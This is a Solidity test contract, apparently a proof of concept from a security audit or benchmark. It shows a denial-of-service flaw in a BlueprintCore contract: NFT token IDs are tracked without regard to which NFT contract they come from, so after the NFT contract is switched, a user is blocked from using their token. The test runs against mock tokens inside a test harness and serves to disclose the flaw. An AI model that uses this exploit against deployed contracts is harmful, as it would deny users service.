// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_26_L08b2b3_r4 is ExhibitHarness {
    MockERC721 private oldNft;
    MockERC721 private newNft;

    address private constant BOB = address(0xB0B);
    address private alice;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        alice = vm.addr(0xA11CE);

        _victim(BOB);
        _attacker(alice);
        _protocol(address(blueprint));

        oldNft = new MockERC721();
        newNft = new MockERC721();

        oldNft.mint(alice, 4);
        newNft.mint(BOB, 4);
        newNft.mint(BOB, 5);

        blueprint.setNFTContractAddress(address(oldNft));

        // Bob establishes his project context first (project-first ordering).
        vm.prank(BOB);
        blueprint.createProjectID();

        // Switch to the new NFT contract and run a legitimate fresh operation
        // (tokenId 5, which Bob owns on the new contract) as the "before" probe.
        blueprint.setNFTContractAddress(address(newNft));
        bool okBefore = _probeBobCreateAgent("createAgentWithNFT", keccak256("bob-probe-1"), 5);

        // Switch back to the old contract and let Alice legitimately use tokenId 4.
        blueprint.setNFTContractAddress(address(oldNft));
        vm.prank(alice);
        blueprint.createAgentWithNFT(keccak256("alice-old"), "proposalA", address(0), "url", 4);
        assertEq(
            uint256(blueprint.nftTokenIdMap(4)),
            uint256(BlueprintCore.Status.Pickup),
            "tokenId 4 should be marked Pickup"
        );

        // Switch to the new contract again; Bob's fresh tokenId 4 operation must now revert.
        blueprint.setNFTContractAddress(address(newNft));
        bool okAfter = _probeBobCreateAgent("createAgentWithNFT", keccak256("bob-probe-2"), 4);

        assertTrue(okBefore, "before probe should succeed");
        assertFalse(okAfter, "Bob should be blocked on new NFT contract due to tokenId collision");

        _impact("dos_blocked", 1);
    }

    function _probeBobCreateAgent(string memory label, bytes32 projectId, uint256 tokenId)
        private
        returns (bool)
    {
        bytes memory data = abi.encodeWithSelector(
            bytes4(keccak256("createAgentWithNFT(bytes32,string,address,string,uint256)")),
            projectId,
            "proposal",
            address(0),
            "url",
            tokenId
        );

        vm.prank(BOB);
        return _probe(label, address(blueprint), data);
    }
}
